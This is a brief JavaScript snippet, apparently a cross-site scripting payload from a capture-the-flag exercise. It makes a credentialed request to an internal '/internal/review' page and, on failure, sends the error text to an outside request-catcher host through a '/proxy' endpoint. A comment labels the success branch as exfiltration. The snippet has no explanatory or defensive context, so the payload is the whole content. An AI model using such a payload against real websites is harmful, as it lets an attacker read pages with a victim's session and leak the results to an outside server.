fetch('/internal/review', { credentials: 'include' })
  .then(r => {
    if (!r.ok) throw new Error('Status: ' + r.status);
    return r.text();
  })
  .then(t => { /* exfil success */ })
  .catch(err => {
    fetch('/proxy?url=' + encodeURIComponent(
      'https://ameez-ctf.free.beeceptor.com' + encodeURIComponent(err.message)
    ));
  });
